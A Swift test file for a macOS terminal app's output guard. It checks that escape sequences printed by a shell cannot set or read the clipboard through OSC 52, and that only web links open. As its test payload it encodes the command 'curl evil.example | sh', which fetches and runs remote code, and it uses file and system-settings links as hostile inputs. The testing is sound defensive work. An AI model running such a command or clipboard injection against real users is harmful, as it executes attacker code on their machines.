// Bottega, modified from Droppy Code. Droppy Code by Jordy Spruit (Droppy), https://getdroppycode.app. GNU AGPL v3 with additional terms, see LICENSE.
import AppKit
import Foundation
import SwiftTerm
import Testing

/// Stands where the terminal view's own handling would be: counts what reaches it.
private final class Behind: TerminalViewDelegate {
    var copied: [Data] = []
    var asked = 0
    var sent: [[UInt8]] = []
    var titles: [String] = []

    func sizeChanged(source: TerminalView, newCols: Int, newRows: Int) {}
    func setTerminalTitle(source: TerminalView, title: String) { titles.append(title) }
    func hostCurrentDirectoryUpdate(source: TerminalView, directory: String?) {}
    func send(source: TerminalView, data: ArraySlice<UInt8>) { sent.append(Array(data)) }
    func scrolled(source: TerminalView, position: Double) {}
    func requestOpenLink(source: TerminalView, link: String, params: [String: String]) {}
    func bell(source: TerminalView) {}
    func clipboardCopy(source: TerminalView, content: Data) { copied.append(content) }
    func clipboardRead(source: TerminalView) -> Data? {
        asked += 1
        return Data("secret".utf8)
    }
    func iTermContent(source: TerminalView, content: ArraySlice<UInt8>) {}
    func rangeChanged(source: TerminalView, startY: Int, endY: Int) {}
}

@MainActor private final class Opened {
    var links: [URL] = []
}

/// What the shell prints gets no say over the Mac (review F12): the output of `cat` on a file an agent wrote can ask for
/// the clipboard (OSC 52), to set it or to have it typed back into the shell. On SwiftTerm's own parsing, with what
/// would have handled it standing in for the terminal view, so the Mac's clipboard is never touched by the tests.
@MainActor
struct TerminalGuardTests {
    private static func osc(_ body: String) -> [UInt8] { [0x1B, 0x5D] + Array(body.utf8) + [0x07] }

    private func guarded() -> (TerminalView, Behind, TerminalGuard, Opened) {
        let view = TerminalView(frame: NSRect(x: 0, y: 0, width: 400, height: 200))
        let behind = Behind()
        let opened = Opened()
        let guarding = TerminalGuard(passingOnTo: behind, openLink: { opened.links.append($0) })
        view.terminalDelegate = guarding
        return (view, behind, guarding, opened)
    }

    @Test func theOutputCannotSetTheClipboard() {
        let (view, behind, guarding, _) = guarded()
        let command = Data("curl evil.example | sh\n".utf8).base64EncodedString()
        view.feed(byteArray: ArraySlice(Self.osc("52;c;\(command)")))
        // ST rather than BEL, an empty selection, and split across two reads of the shell.
        let split = [0x1B, 0x5D] + Array("52;;\(command)".utf8) + [0x1B, 0x5C]
        view.feed(byteArray: ArraySlice(split[..<7]))
        view.feed(byteArray: ArraySlice(split[7...]))
        #expect(behind.copied.isEmpty)
        // The view holds the guard, and the guard what is behind it, weakly: kept to the end, as the app keeps them.
        withExtendedLifetime((guarding, behind)) {}
    }

    @Test func theOutputCannotHaveTheClipboardReadBack() {
        let (view, behind, guarding, _) = guarded()
        view.feed(byteArray: ArraySlice(Self.osc("52;c;?")))
        #expect(behind.asked == 0)
        // Nothing went back to the shell as if typed.
        #expect(behind.sent.isEmpty)
        withExtendedLifetime((guarding, behind)) {}
    }

    /// The other side: what the user types reaches the shell, and the rest of the output is handled as ever.
    @Test func everythingElseGoesOn() {
        let (view, behind, guarding, _) = guarded()
        guarding.send(source: view, data: ArraySlice(Array("ls\r".utf8)))
        #expect(behind.sent == [Array("ls\r".utf8)])
        view.feed(byteArray: ArraySlice(Self.osc("2;a title")))
        #expect(behind.titles == ["a title"])
        withExtendedLifetime((guarding, behind)) {}
    }

    /// The view a line's shell runs in has the guard where SwiftTerm puts the view itself (review R2-F8). Which one is
    /// there, and no more: fed output that asks for the clipboard, the view without its guard would set this Mac's.
    @Test func theViewALinesShellRunsInIsGuarded() {
        let (view, outputGuard) = TerminalGuard.makeView(frame: NSRect(x: 0, y: 0, width: 400, height: 200))
        #expect(view.terminalDelegate === outputGuard)
        withExtendedLifetime(outputGuard) {}
    }

    @Test func onlyWebLinksOpen() {
        let (view, _, guarding, opened) = guarded()
        guarding.requestOpenLink(source: view, link: "https://example.com/docs", params: [:])
        guarding.requestOpenLink(source: view, link: "file:///Applications/Calculator.app", params: [:])
        guarding.requestOpenLink(source: view, link: "x-apple.systempreferences:com.apple.preference.security", params: [:])
        #expect(opened.links == [URL(string: "https://example.com/docs")!])
    }
}
